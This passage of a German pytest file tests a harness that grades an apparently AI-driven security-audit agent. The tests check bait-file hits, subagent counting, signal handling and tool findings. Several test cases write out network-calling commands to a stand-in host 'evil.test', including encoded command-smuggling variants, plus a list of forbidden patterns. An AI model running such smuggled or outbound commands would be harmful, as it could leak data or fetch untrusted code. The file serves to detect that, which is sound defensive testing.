                     "src/routes/invoices.js, src/routes/x.js", "invoices.js (Zeile 42)", "siehe `invoices.js`",
                     "invoices.js:42-50", "src/routes/invoices.js – Zeilen 42 bis 50", "**src/routes/invoices.js**",
                     "ＳＲＣ/routes/invoices.js:42-50", "Datei: src/routes/invoices.js."]


@pytest.mark.parametrize("pfad", TEILSTRING_KOEDER)
def test_koeder_teilstring_haertung_a5a(bericht, erwartung, pfad):
    """Der Köder-Pfad (oder sein Dateiname als Pfadsegment) irgendwo im Pfadfeld ist ein Köder-Treffer."""
    befund(bericht, "src/routes/invoices.js").update(datei=pfad, stufe="P1", status="bestätigt", poc=f"{POC} anfrage")
    assert any("K2" in f for f in auswertung.pruefe_koeder(bericht, erwartung)), pfad


@pytest.mark.parametrize("pfad", ["src/routes/myinvoices.js", "src/routes/invoices.json", "src/routes/invoices.jsx",
                                  "src/routes/invoices.js.bak", "src/routes/old-invoices.js", "src/routes/invoices"])
def test_koeder_teilstring_keine_fehlalarme_haertung_a5a(bericht, erwartung, pfad):
    befund(bericht, "src/routes/invoices.js").update(datei=pfad, stufe="P1", status="bestätigt")
    assert not any("K2" in f for f in auswertung.pruefe_koeder(bericht, erwartung)), pfad


def test_recall_zaehlt_teilstring_nicht_haertung_a5a(bericht, erwartung):
    """Nur Köder sind fail-closed; eine Lücke gilt nur bei normalisiert gleichem Pfad als gefunden."""
    befund(bericht, "src/routes/projects.js")["datei"] = "src/routes/projects.js (Zeile 12)"
    assert any("L1" in f for f in auswertung.pruefe_recall(bericht, erwartung))


def tief(wert, n=60):
    for _ in range(n):
        wert = {"n": wert}
    return wert


def test_zu_tiefer_agent_start_macht_d6_rot_haertung_a5b(bericht, erwartung, stream):
    ereignis = {"type": "user", "message": tief({"type": "tool_use", "id": "x", "name": "Agent", "input": {}})}
    ueberlauf = []
    assert auswertung.zaehle_subagenten([ereignis], ueberlauf) == 0 and ueberlauf == ["user"]
    e = alles(bericht, erwartung, stream + [ereignis])
    d6 = e["dod"]["TF1-D6"]
    assert d6["ok"] is False and any("zu tief" in d for d in d6["details"]), d6
    assert e["ok"] is False
    assert alles(bericht, erwartung, stream)["dod"]["TF1-D6"]["ok"] is True


def test_zaehle_subagenten_ohne_ueberlaufliste_bleibt_kompatibel_haertung_a5b():
    assert auswertung.zaehle_subagenten([tool_use("a", "Agent", {})]) == 1


def abgeschnitten(command, rest=""):
    return ('{"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "t9", "name": "Bash", '
            '"input": {"command": "' + command + rest)


def netz_letzte(bericht, zeile):
    return auswertung.pruefe_netz([bash("a", "ls")], bericht, MUSTER, zeile)


@pytest.mark.parametrize("zeile", [
    '{"type": "user", "message": {"content": [{"type": "tool_result", "content": "<a href=\\"http://evil.test/x\\">hi</a> status: 200 http://evil.test/y',
    '{"type": "user", "content": "Antwort der App: http://evil.test/ und curl evil.test steht im Body',
    abgeschnitten("python3 -I /x/security-audit/scripts/poc.py anfrage --lauf 0a1b2c3d --rolle p1 --pfad /x"),
    abgeschnitten("python3 -I /x/security-audit/scripts/poc.py anfrage --pfad /api?u=http%3A%2F%2Flocalhost%3A3000"),
    abgeschnitten("grep -rn curl src/"),
    '{"type": "assistant", "message": {"con',
])
def test_abgeschnittene_zeile_ohne_command_verstoss_ist_ok_haertung_a5c(bericht, zeile):
    """Nur der Wert von "command" geht durch die Netzregel; URLs in übrigem Rohtext (poc-Ausgabe) sind kein Verstoß."""
    assert netz_letzte(bericht, zeile) == []


@pytest.mark.parametrize("zeile", [
    abgeschnitten("curl http://evil.test/x"),
    abgeschnitten("curl evil.test"),
    abgeschnitten("ls\\u003bcurl evil.test"),                    # `;` nur dekodiert sichtbar
    abgeschnitten("ls\\ncurl evil.test"),                          # Zeilenumbruch nur dekodiert
    abgeschnitten("curl evil.test \\u00"),                         # Escape mitten abgeschnitten
    abgeschnitten("ls\\u003bcurl evil.test \\u00"),             # dekodieren nötig UND Escape abgeschnitten
    abgeschnitten("echo \\\"a\\\"; curl evil.test"),
    abgeschnitten("python3 -I /x/security-audit/scripts/poc.py a ; curl http://localhost/"),
    abgeschnitten("echo ok", '"}}, {"type": "tool_use", "name": "Bash", "input": {"command": "wget evil.test'),
])
def test_abgeschnittene_zeile_command_wird_geprueft_haertung_a5c(bericht, zeile):
    fehler = netz_letzte(bericht, zeile)
    assert any("letzte Stream-Zeile" in f for f in fehler), (zeile, fehler)


@pytest.mark.parametrize("zeile", [
    '{"type": "user", "content": "Antwort enthält fixture.invalid',
    '{"type": "user", "content": "Antwort enth%C3%A4lt FIXTURE%2Einvalid',
    abgeschnitten("echo ｆｉｘｔｕｒｅ.invalid"),
    '{"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "WebFetch", "input": {"ur',
])
def test_abgeschnittene_zeile_verbotene_muster_im_rohtext_haertung_a5c(bericht, zeile):
    assert any("letzte Stream-Zeile" in f for f in netz_letzte(bericht, zeile)), zeile


@pytest.mark.parametrize("muster_text", ["ｆｉｘｔｕｒｅ.invalid", "ﬁxture.invalid", "FIXTURE.ｉｎｖａｌｉｄ", "fixture．invalid"])
def test_verbotene_muster_nfkc_haertung_a5d(bericht, muster_text):
    assert auswertung._verbotene(f"echo {muster_text}", MUSTER) == MUSTER
    assert auswertung.pruefe_netz([bash("a", f"echo {muster_text}")], bericht, MUSTER)
    assert auswertung.pruefe_netz([tool_use("w", "Fetcher", {"url": f"http://localhost/?q={muster_text}"})], bericht, MUSTER)
    befund(bericht, "src/routes/projects.js")["poc"] = f"{POC} anfrage --pfad /x?h={muster_text}"
    assert any("S-1" in f for f in auswertung.pruefe_netz([], bericht, MUSTER))


def test_verbotene_muster_nfkc_muster_selbst_haertung_a5d():
    assert auswertung._verbotene("echo fixture.invalid", ["ｆｉｘｔｕｒｅ.invalid"]) == ["ｆｉｘｔｕｒｅ.invalid"]
    assert auswertung._verbotene("echo harmlos", ["ｆｉｘｔｕｒｅ.invalid"]) == []


def test_signal_direkt_nach_dem_start_beendet_kind_trotzdem_haertung_a7(ev, monkeypatch, capsys):
    """Das Signal kommt, nachdem das Kind existiert, aber bevor `_lauf` sein Popen-Objekt kennt: der Handler setzt nur ein
    Flag; `_lauf` prüft es direkt nach der Zuweisung von `p` und beendet die eigene Prozessgruppe."""
    ev.modus("haengt")
    echtes, gestartet = run_eval._kind_starten, []

    def bombe(cmd, cwd, env, stdout, stderr):
        p = echtes(cmd, cwd, env, stdout, stderr)
        if "json" in cmd:                                  # Smoke-Test normal durchlassen
            return p
        gestartet.append(p)
        for _ in range(100):                               # Enkel soll existieren, bevor das Signal kommt
            if ev.kind.exists() and ev.kind.read_text():
                break
            time.sleep(0.1)
        signal.raise_signal(signal.SIGTERM)                # echtes Signal nach Popen, vor der Zuweisung
        return p

    monkeypatch.setattr(run_eval, "_kind_starten", bombe)
    assert run_eval.main(["--fixture", "fixture-web", "--timeout", "120"]) == 143
    (p,) = gestartet
    try:
        p.wait(timeout=15)                                 # Fake-claude beendet, nicht mehr in `time.sleep(60)`
    except subprocess.TimeoutExpired:
        p.kill()
        pytest.fail("Kindprozess nach Signal nicht beendet")
    assert ev.kind.read_text(), "Enkelprozess wurde nie gestartet (Test sinnlos)"
    for _ in range(50):
        if not _lebt(int(ev.kind.read_text())):
            break
        time.sleep(0.1)
    else:
        pytest.fail("Enkelprozess der Gruppe lebt noch")


@pytest.fixture
def abbruch_handler():
    """SIGTERM-Handler wie in `main` (setzt nur das Flag), nur im Hauptthread; danach der alte. Flag zurückgesetzt."""
    alt = signal.signal(signal.SIGTERM, run_eval._signal_handler)
    run_eval._abbruch_signal = None
    yield
    run_eval._abbruch_signal = None
    signal.signal(signal.SIGTERM, alt)


def _kind_mit_signal(monkeypatch, gestartet):
    """Ersetzt `_kind_starten`: startet ein eigenes `sleep`-Kind in eigener Sitzung und ruft danach den Signalhandler
    auf (wie ein Signal, das nach dem echten Start eintrifft, bevor `_lauf` das Popen-Objekt zugewiesen hat)."""
    def bombe(cmd, cwd, env, stdout, stderr):
        p = subprocess.Popen(["sleep", "30"], stdin=subprocess.DEVNULL, stdout=stdout, stderr=stderr,
                             start_new_session=True)
        gestartet.append(p)
        run_eval._signal_handler(signal.SIGTERM, None)
        return p

    monkeypatch.setattr(run_eval, "_kind_starten", bombe)


def _eigenes_kind_per_sigterm_beendet(gestartet):
    (p,) = gestartet
    try:
        p.wait(timeout=3)
    except subprocess.TimeoutExpired:
        p.kill()                                           # eigenes Popen-Objekt
        p.wait()
        pytest.fail("eigenes Kind nach Signal im Start nicht innerhalb von 3 s beendet")
    assert p.returncode == -signal.SIGTERM, "Kind muss per SIGTERM enden (nicht per SIGKILL nach Wartezeit)"


def test_signal_handler_setzt_nur_das_flag_und_wirft_nichts(abbruch_handler):
    assert run_eval._abbruch_signal is None
    assert run_eval._signal_handler(signal.SIGHUP, None) is None
    assert run_eval._abbruch_signal == signal.SIGHUP
    with pytest.raises(run_eval.Abbruch) as e:
        run_eval._abbruch_pruefen()
    assert e.value.signum == signal.SIGHUP


def test_signal_im_start_beendet_eigenes_kind_lauf(tmp_path, monkeypatch, abbruch_handler):
    gestartet: list = []
    _kind_mit_signal(monkeypatch, gestartet)
    t0 = time.monotonic()
    with pytest.raises(run_eval.Abbruch):
        run_eval._lauf(["claude"], str(tmp_path), {}, str(tmp_path / "s"), str(tmp_path / "e"), 60)
    assert time.monotonic() - t0 < 3
    _eigenes_kind_per_sigterm_beendet(gestartet)


def test_signal_im_start_beendet_eigenes_kind_smoke_test(tmp_path, monkeypatch, abbruch_handler):
    gestartet: list = []
    _kind_mit_signal(monkeypatch, gestartet)
    t0 = time.monotonic()
    with pytest.raises(run_eval.Abbruch):
        run_eval._smoke_test([], str(tmp_path), {})
    assert time.monotonic() - t0 < 3
    _eigenes_kind_per_sigterm_beendet(gestartet)


def _kind_sleep_und_spaeteres_signal(monkeypatch, gestartet, verzoegerung):
    """Startet ein eigenes `sleep`-Kind; der Handler wird erst nach `verzoegerung` s aufgerufen (Signal in der Warteschleife)."""
    import threading

    def starten(cmd, cwd, env, stdout, stderr):
        p = subprocess.Popen(["sleep", "30"], stdin=subprocess.DEVNULL, stdout=stdout, stderr=stderr,
                             start_new_session=True)
        gestartet.append(p)
        t = threading.Timer(verzoegerung, run_eval._signal_handler, args=(signal.SIGHUP, None))
        t.daemon = True
        t.start()
        return p

    monkeypatch.setattr(run_eval, "_kind_starten", starten)


def test_signal_in_der_warteschleife_beendet_kind_lauf(tmp_path, monkeypatch, abbruch_handler):
    gestartet: list = []
    _kind_sleep_und_spaeteres_signal(monkeypatch, gestartet, 0.3)
    t0 = time.monotonic()
    with pytest.raises(run_eval.Abbruch) as e:
        run_eval._lauf(["claude"], str(tmp_path), {}, str(tmp_path / "s"), str(tmp_path / "e"), 60)
    assert e.value.signum == signal.SIGHUP and time.monotonic() - t0 < 3
    _eigenes_kind_per_sigterm_beendet(gestartet)


def test_signal_in_der_warteschleife_beendet_kind_smoke_test(tmp_path, monkeypatch, abbruch_handler):
    gestartet: list = []
    _kind_sleep_und_spaeteres_signal(monkeypatch, gestartet, 0.3)
    t0 = time.monotonic()
    with pytest.raises(run_eval.Abbruch) as e:
        run_eval._smoke_test([], str(tmp_path), {})
    assert e.value.signum == signal.SIGHUP and time.monotonic() - t0 < 3
    _eigenes_kind_per_sigterm_beendet(gestartet)


def test_signal_vor_dem_start_startet_kein_kind(tmp_path, monkeypatch, abbruch_handler):
    def nie(*a, **kw):
        raise AssertionError("Kind gestartet trotz anstehendem Abbruch")

    monkeypatch.setattr(run_eval, "_kind_starten", nie)
    run_eval._signal_handler(signal.SIGTERM, None)
    with pytest.raises(run_eval.Abbruch):
        run_eval._lauf(["claude"], str(tmp_path), {}, str(tmp_path / "s"), str(tmp_path / "e"), 60)
    with pytest.raises(run_eval.Abbruch):
        run_eval._smoke_test([], str(tmp_path), {})


MASKE_AUSGEBEN = ("import json, signal; "
                  "print(json.dumps(sorted(int(s) for s in signal.pthread_sigmask(signal.SIG_BLOCK, []))))")


def test_kind_erbt_keine_signalmaske_haertung_i1(tmp_path, monkeypatch, abbruch_handler):
    """Das Kind (python3, gibt seine Signalmaske aus) hat SIGTERM/SIGHUP/SIGINT nicht gesperrt; der Elternprozess sperrt
    beim Start auch nichts."""
    echtes, eltern_masken = run_eval._kind_starten, []

    def beobachten(*a, **kw):
        eltern_masken.append(signal.pthread_sigmask(signal.SIG_BLOCK, []))
        return echtes(*a, **kw)

    monkeypatch.setattr(run_eval, "_kind_starten", beobachten)
    stream = tmp_path / "stream"
    lauf = run_eval._lauf([sys.executable, "-c", MASKE_AUSGEBEN], str(tmp_path), dict(os.environ), str(stream),
                          str(tmp_path / "err"), 30)
    assert lauf["rc"] == 0
    maske = json.loads(stream.read_text())
    for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
        assert int(sig) not in maske, (sig, maske)
        assert sig not in eltern_masken[0]
    p = run_eval._kind_starten([sys.executable, "-c", MASKE_AUSGEBEN], str(tmp_path), dict(os.environ),
                               subprocess.PIPE, subprocess.PIPE)
    out, _ = p.communicate(timeout=30)
    assert int(signal.SIGTERM) not in json.loads(out)


def test_main_setzt_handler_fuer_term_hup_int_und_setzt_flag_zurueck_haertung_i1(monkeypatch):
    gesehen = {}

    def fake_main(argv):
        gesehen["flag"] = run_eval._abbruch_signal
        for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
            gesehen[sig] = signal.getsignal(sig) is run_eval._signal_handler
        return 0

    alt = {sig: signal.getsignal(sig) for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT)}
    run_eval._abbruch_signal = signal.SIGTERM                 # Rest eines früheren Laufs
    monkeypatch.setattr(run_eval, "_main", fake_main)
    try:
        assert run_eval.main([]) == 0
    finally:
        run_eval._abbruch_signal = None
    assert gesehen["flag"] is None
    assert all(gesehen[s] for s in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT))
    assert {sig: signal.getsignal(sig) for sig in alt} == alt  # Handler nach `main` wiederhergestellt


@pytest.mark.parametrize("sig,code", [(signal.SIGTERM, 143), (signal.SIGHUP, 129), (signal.SIGINT, 130)])
def test_main_gibt_128_plus_signal_zurueck_haertung_i1(monkeypatch, sig, code):
    def fake_main(argv):
        raise run_eval.Abbruch(sig)

    monkeypatch.setattr(run_eval, "_main", fake_main)
    assert run_eval.main([]) == code


def test_start_fehler_im_lauf_bleibt_der_urspruengliche_fehler_haertung_a7(tmp_path, monkeypatch):
    """Scheitert der Start selbst, kommt der Originalfehler an (kein UnboundLocalError/AttributeError aus dem Aufräumen)."""
    def kaputt(*a, **kw):
        raise FileNotFoundError("claude")

    monkeypatch.setattr(run_eval, "_kind_starten", kaputt)
    with pytest.raises(FileNotFoundError):
        run_eval._lauf(["claude"], str(tmp_path), {}, str(tmp_path / "s"), str(tmp_path / "e"), 5)
    ok, grund = run_eval._smoke_test([], str(tmp_path), {})
    assert ok is False and "nicht startbar" in grund


# ------------------------------------------------------------------------------------ Härtung TF1-B5 / B6 (Eval)

def test_docker_aufraeumen_meldet_nicht_lesbare_listen_haertung_b5(ev, capsys):
    """Nicht lesbares Docker ist nicht „nichts übrig“: Rückgabe False und eine Meldung."""
    ev.docker_state.write_text(json.dumps({"kaputt": True, "container": [], "netze": [], "images": []}))
    assert run_eval.docker_aufraeumen({"0a1b2c3d"}) is False
    assert "nicht lesbar" in capsys.readouterr().err


def test_docker_aufraeumen_sauber_bleibt_true_haertung_b5(ev):
    assert run_eval.docker_aufraeumen({"0a1b2c3d"}) is True


def test_opus_md_lesen_nennt_die_quelle_haertung_b5(tmp_path, monkeypatch, capsys):
    text = run_eval._opus_md_lesen()                              # echtes Repo: agents/opus-xhigh.md
    assert "opus-xhigh" in text or "description" in text
    assert os.path.join("agents", "opus-xhigh.md") in capsys.readouterr().err
    leer = tmp_path / "skill-ohne-agents" / "security-audit"
    leer.mkdir(parents=True)
    home = tmp_path / "home"
    (home / ".claude" / "agents").mkdir(parents=True)
    (home / ".claude" / "agents" / "opus-xhigh.md").write_text("---\ndescription: x\n---\nrumpf\n", encoding="utf-8")
    monkeypatch.setattr(run_eval, "SKILL_DIR", str(leer))
    monkeypatch.setenv("HOME", str(home))
    assert "rumpf" in run_eval._opus_md_lesen()
    fehler = capsys.readouterr().err
    assert str(home) in fehler and "Ersatz" in fehler            # Fallback auf die Home-Datei ist sichtbar


def test_bericht_lesen_nimmt_den_bericht_nicht_eine_anfragedatei_haertung_b6(tmp_path):
    """Prüfer legen Request-Bodys als .json im Ausgabeordner ab; der neueste .json ist nicht automatisch der Bericht."""
    ordner = tmp_path / "ausgabe" / "repo"
    ordner.mkdir(parents=True)
    bericht_pfad = ordner / "2026-11-09-abc1234.json"
    bericht_pfad.write_text(json.dumps({"version": 1, "befunde": []}), encoding="utf-8")
    anfrage = ordner / "daten-p1-1.json"
    anfrage.write_text(json.dumps({"titel": "x"}), encoding="utf-8")
    os.utime(bericht_pfad, (1000, 1000))
    os.utime(anfrage, (2000, 2000))                               # neuer als der Bericht
    daten, pfad = run_eval._bericht_lesen(str(ordner))
    assert pfad == str(bericht_pfad) and daten == {"version": 1, "befunde": []}


def test_bericht_lesen_ohne_bericht_unter_den_json_haertung_b6(tmp_path):
    (tmp_path / "daten-p1-1.json").write_text("{}", encoding="utf-8")
    daten, _pfad = run_eval._bericht_lesen(str(tmp_path))
    assert daten is None


def test_eval_laeuft_nicht_parallel_haertung_b6(ev, capsys):
    """Zwei Eval-Läufe räumen sonst gegenseitig alles mit Präfix security-audit- ab."""
    import fcntl
    fd = os.open(os.path.join(os.path.realpath(tempfile.gettempdir()), "security-audit-eval.lock"),
                 os.O_RDWR | os.O_CREAT, 0o600)
    fcntl.flock(fd, fcntl.LOCK_EX)
    try:
        assert run_eval.main(["--fixture", "fixture-web", "--timeout", "5"]) == 7
    finally:
        os.close(fd)
    assert "anderer Eval-Lauf" in capsys.readouterr().err
    assert ev.docker() == [] and ev.aufrufe() == []               # nichts angefasst
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web"]) == 0       # Sperre frei: läuft (und gibt sie wieder frei)
    assert run_eval.main(["--fixture", "fixture-web"]) == 0


# ------------------------------------------------------------------------------------ Smoke-Test: Ausgabeformat der CLI

@pytest.mark.parametrize("text, ok", [
    ('{"type": "result", "is_error": false, "result": "ok"}', True),
    ('{"type": "result", "is_error": true, "result": "401"}', False),
    ('[{"type": "system"}, {"type": "assistant"}, {"type": "result", "is_error": false, "result": "ok"}]', True),
    ('[{"type": "system"}, {"type": "result", "is_error": true, "result": "401"}]', False),
    ('[{"type": "system"}, {"type": "assistant"}]', False),
    ('[]', False),
    ('"ok"', False),
    ('kein json', False),
])
def test_smoke_antwort_objekt_und_liste(text, ok):
    """CLI 2.1.x liefert `--output-format json` als Nachrichtenliste; das letzte `result`-Objekt entscheidet."""
    assert run_eval._smoke_antwort(text)[0] is ok


# ------------------------------------------------------------------------------------ TF2: Werkzeugbefunde, Secret, Hinweise

import hashlib  # noqa: E402

import bericht as bericht_schema  # noqa: E402

SECRET_WERT_TEST = "aB3dE5gH7jK9mN1pQ3rS5tU7vW9xY1zA"      # ausgedachter 32-Zeichen-Wert, nur für diese Tests
SECRET_COMMIT = "0123456789abcdef0123456789abcdef01234567"
GITLEAKS = shutil.which("gitleaks")


@pytest.fixture
def erw_deps():
    return _json(os.path.join(HIER, "expected", "fixture-deps.json"))


@pytest.fixture
def erw_ohne():
    return _json(os.path.join(HIER, "expected", "fixture-web-ohne.json"))


@pytest.fixture
def secret_info():
    return {"sha256": hashlib.sha256(SECRET_WERT_TEST.encode()).hexdigest(), "commit": SECRET_COMMIT, "laenge": 32}


def wbefund(nr, werkzeug, datei, zeile, stufe, **extra):
    """Schema-gültiger Werkzeugbefund (`unbestätigt`, ein Eintrag im Code-Pfad), `extra` überschreibt Felder."""
    b = {"id": f"S-{nr}", "stufe": stufe, "status": "unbestätigt", "datei": datei, "zeile": zeile,
         "kategorie": "A07" if werkzeug == "gitleaks" else "A03", "titel": "Werkzeugbefund", "werkzeug": werkzeug,
         "beschreibung": "Werkzeugbefund, kein Request-Beleg möglich", "szenario": "x", "erwartet": "x", "klasse": "x",
         "ohne_anmeldung": False, "mandantenuebergreifend": False, "code_pfad": [f"{datei}:{zeile}"]}
    if werkzeug == "osv-scanner":
        b["pakete"] = [{"name": "lodash", "version": "4.17.20", "advisories": ["GHSA-35jh-r3h4-6jhm"]}]
    elif werkzeug == "gitleaks":
        b["commits"] = [SECRET_COMMIT]
    else:
        b["klasse"] = "installation-ohne-lockfile-treue"
    b.update(extra)
    return b


@pytest.fixture
def deps_bericht():
    """Bericht zu fixture-deps, der die Erwartung `fixture-deps.json` erfüllt (W1 bis W4)."""
    return {"version": 1, "repo": "fixture-deps", "sha": "0" * 40, "datum": "2026-11-10", "teilpfad": None,
            "projekt": None, "karte": [], "hinweise": [],
            "befunde": [
                wbefund(1, "osv-scanner", "src/routes/vorlage.js", 7, "P1",
                        code_pfad=["package-lock.json:453", "src/routes/vorlage.js:2", "src/routes/vorlage.js:7"]),
                wbefund(2, "osv-scanner", "package-lock.json", 528, "P2",
                        pakete=[{"name": "minimist", "version": "1.2.5", "advisories": ["GHSA-xvch-5gv4-984h"]}]),
                wbefund(3, "gitleaks", "config/keys.js", 1, "P1"),
                wbefund(4, "lieferkette", "Dockerfile", 4, "P2", klasse="installation-ohne-lockfile-treue")]}


def alles2(bericht, erwartung, stream, secret_info=None, quellen=None, **kw):
    if quellen is None:
        quellen = {"stream": "nichts Besonderes", "ausgabe/x.md": "Bericht ohne Wert"}
    return alles(bericht, erwartung, stream, secret_info=secret_info, geheim_quellen=quellen, **kw)


def ohne_bericht(bericht):
    """Bericht eines Laufs ohne Docker: nichts ist `bestätigt`, die P1/P2 tragen einen Code-Pfad."""
    for b in bericht["befunde"]:
        if b["status"] == "bestätigt":
            b["status"] = "unbestätigt"
            b.pop("poc", None)
            b["code_pfad"] = ["src/a.js:3", "src/b.js:7"]
    bericht["hinweise"] = ["gitleaks fehlt: nicht installiert (brew install gitleaks)",
                           "osv-scanner fehlt: nicht installiert (brew install osv-scanner)"]
    bericht["befunde"].append(wbefund(20, "lieferkette", "package.json", 1, "P2", klasse="lockfile-fehlt"))
    return bericht


def test_erwartungen_tf2_gueltig(erw_deps, erw_ohne):
    assert erw_deps["fixture"] == "fixture-deps" and erw_deps["koeder_pruefen"] is False and erw_deps["secret"] is True
    assert erw_deps["verbotene_muster"] == ["fixture.invalid"]
    assert [(e["id"], e["dod"]) for e in erw_deps["eintraege"]] == [("W1", "TF2-D1"), ("W2", "TF2-D1"), ("W3", "TF2-D2"),
                                                                    ("W4", "TF2-D3")]
    assert erw_ohne["fixture"] == "fixture-web" and erw_ohne["alle_unbestaetigt"] is True
    assert erw_ohne["werkzeug_hinweise"] == ["gitleaks fehlt", "osv-scanner fehlt"]
    web = _json(os.path.join(HIER, "expected", "fixture-web.json"))
    assert erw_ohne["eintraege"][:len(web["eintraege"])] == web["eintraege"]
    assert [e["id"] for e in erw_ohne["eintraege"][len(web["eintraege"]):]] == ["W1"]


def test_deps_bericht_schema_gueltig(deps_bericht):
    assert bericht_schema.pruefe_schema(deps_bericht) == []
    assert bericht_schema.pruefe_schema(ohne_bericht(_json(os.path.join(TESTDATEN, "bericht_ok.json")))) == []


# --- TF2-D1: Abhängigkeiten ---

def test_auswertung_tf2_d1_ok(deps_bericht, erw_deps, stream, secret_info):
    e = alles2(deps_bericht, erw_deps, stream, secret_info)
    assert set(e["dod"]) == {"TF1-D3", "TF1-D4", "TF1-D5", "TF1-D6", "TF1-D7", "TF2-D1", "TF2-D2", "TF2-D3"}
    assert all(d["ok"] and d["details"] == [] for d in e["dod"].values()), e["dod"]
    assert e["ok"] is True
    assert list(e["dod"]) == sorted(e["dod"], key=lambda k: (k[:3] != "TF1", k))      # feste Reihenfolge
    json.dumps(e)


def test_auswertung_tf2_d1_stufe_ausserhalb_stufen_rot(deps_bericht, erw_deps, stream, secret_info):
    befund(deps_bericht, "src/routes/vorlage.js")["stufe"] = "P2"             # lodash nur P2: Erreichbarkeit nicht belegt
    e = alles2(deps_bericht, erw_deps, stream, secret_info)
    assert e["dod"]["TF2-D1"]["ok"] is False
    assert any("W1" in d and "P2" in d for d in e["dod"]["TF2-D1"]["details"])
    assert e["ok"] is False


@pytest.mark.parametrize("stufe, ok", [("P1", False), ("P2", True), ("P3", True)])
def test_auswertung_tf2_d1_minimist_p2_oder_p3(deps_bericht, erw_deps, stream, secret_info, stufe, ok):
    befund(deps_bericht, "package-lock.json")["stufe"] = stufe
    e = alles2(deps_bericht, erw_deps, stream, secret_info)
    assert e["dod"]["TF2-D1"]["ok"] is ok
    assert any("W2" in d for d in e["dod"]["TF2-D1"]["details"]) is (not ok)


def test_auswertung_tf2_d1_fehlt_rot(deps_bericht, erw_deps, stream, secret_info):
    ohne(deps_bericht, "package-lock.json")
    e = alles2(deps_bericht, erw_deps, stream, secret_info)
    assert e["dod"]["TF2-D1"]["ok"] is False and any("W2" in d for d in e["dod"]["TF2-D1"]["details"])
    assert e["dod"]["TF2-D2"]["ok"] is True and e["dod"]["TF2-D3"]["ok"] is True      # nur der betroffene Schlüssel


def test_auswertung_tf2_d1_paket_datei_und_kategorie_muessen_passen(deps_bericht, erw_deps, stream, secret_info):
    b = befund(deps_bericht, "src/routes/vorlage.js")
    b["pakete"] = [{"name": "minimist", "version": "1.2.5", "advisories": ["GHSA-xvch-5gv4-984h"]}]      # falsches Paket
    assert alles2(deps_bericht, erw_deps, stream, secret_info)["dod"]["TF2-D1"]["ok"] is False
    b["pakete"] = [{"name": "lodash", "version": "4.17.20", "advisories": []}, {"name": "x", "version": "1", "advisories": []}]
    z = auswertung.befunde_zuordnen(deps_bericht, erw_deps)
    assert [x["id"] for x in z["W1"]] == ["S-1"]                              # ein Name in pakete[] genügt
    b["datei"] = "src/routes/anderes.js"
    assert auswertung.befunde_zuordnen(deps_bericht, erw_deps)["W1"] == []
    b["datei"] = "./src/routes/vorlage.js"                                    # Pfad normalisiert
    assert [x["id"] for x in auswertung.befunde_zuordnen(deps_bericht, erw_deps)["W1"]] == ["S-1"]
    b["kategorie"] = "A09"
    assert auswertung.befunde_zuordnen(deps_bericht, erw_deps)["W1"] == []


def test_auswertung_tf2_d1_status_bestaetigt_rot(deps_bericht, erw_deps, stream, secret_info):
    b = befund(deps_bericht, "src/routes/vorlage.js")
    b.update(status="bestätigt", poc=f"{POC} anfrage --lauf 0a1b2c3d --rolle p1 --pfad /x")
    e = alles2(deps_bericht, erw_deps, stream, secret_info)
    assert e["dod"]["TF2-D1"]["ok"] is False and any("Status bestätigt" in d for d in e["dod"]["TF2-D1"]["details"])
    assert e["dod"]["TF1-D3"]["ok"] is False                                  # Schema: bestätigt mit werkzeug verboten


def test_werkzeug_befund_nicht_als_luecke(bericht, erwartung):
    """K-b: Ein Befund mit `werkzeug` zählt nie als Lücke, auch wenn Datei und Kategorie passen."""
    b = befund(bericht, "src/routes/search.js")
    b.update(werkzeug="osv-scanner", kategorie="A03",
             pakete=[{"name": "x", "version": "1", "advisories": ["GHSA-aaaa-bbbb-cccc"]}], code_pfad=["src/routes/search.js:12"])
    b.pop("poc", None)
    b["status"] = "unbestätigt"
    z = auswertung.befunde_zuordnen(bericht, erwartung)
    assert z["L2"] == []
    assert any("L2" in f for f in auswertung.pruefe_recall(bericht, erwartung))
    # und ein Code-Befund wird keinem werkzeug-Eintrag zugeordnet
    erw = {**erwartung, "eintraege": [{"id": "W9", "typ": "werkzeug", "dod": "TF2-D1", "dateien": ["src/routes/projects.js"],
                                       "kategorien": ["A01"], "stufen": ["P1"]}]}
    assert auswertung.befunde_zuordnen(bericht, erw)["W9"] == []


def test_tf1_d1_zaehlt_nur_luecke_und_hat_schluessel_nach_eintraegen(deps_bericht, erw_deps, stream, secret_info, bericht,
                                                                     erwartung):
    # nur Werkzeug-Einträge: kein TF1-D1, kein TF1-D2
    assert "TF1-D1" not in alles2(deps_bericht, erw_deps, stream, secret_info)["dod"]
    assert "TF1-D2" not in alles2(deps_bericht, erw_deps, stream, secret_info)["dod"]
    # Lücken und Köder ohne Werkzeug-Einträge: beide Schlüssel (fixture-web)
    assert {"TF1-D1", "TF1-D2"} <= set(alles(bericht, erwartung, stream)["dod"])
    # Lücken ohne Köder: TF1-D1 ja, TF1-D2 nein
    nur_luecken = {**erwartung, "eintraege": [x for x in erwartung["eintraege"] if x["typ"] == "luecke"]}
    d = alles(bericht, nur_luecken, stream)["dod"]
    assert "TF1-D1" in d and "TF1-D2" not in d
    # Köder-Prüfung abgeschaltet: kein TF1-D2
    d = alles(bericht, {**erwartung, "koeder_pruefen": False}, stream)["dod"]
    assert "TF1-D1" in d and "TF1-D2" not in d
    # weder Lücken noch Werkzeug-Einträge (nur Köder): TF1-D1 und TF1-D2 immer, TF1-D1 rot („Erwartung leer“)
    nur_koeder = {**erwartung, "eintraege": [x for x in erwartung["eintraege"] if x["typ"] == "koeder"]}
    d = alles(bericht, nur_koeder, stream)["dod"]
    assert d["TF1-D1"]["ok"] is False and any("Erwartung leer" in x for x in d["TF1-D1"]["details"]) and "TF1-D2" in d
    # TF1-D1 zählt nur `luecke`: ein Werkzeug-Eintrag ersetzt keine Lücke
    gemischt = {**erwartung, "eintraege": erwartung["eintraege"] + [
        {"id": "W9", "typ": "werkzeug", "dod": "TF2-D1", "dateien": ["x.js"], "kategorien": ["A03"], "stufen": ["P1"]}]}
    e = alles(bericht, gemischt, stream)
    assert e["dod"]["TF1-D1"]["ok"] is True and e["dod"]["TF2-D1"]["ok"] is False


def test_flags_defaults(bericht, erwartung, stream):
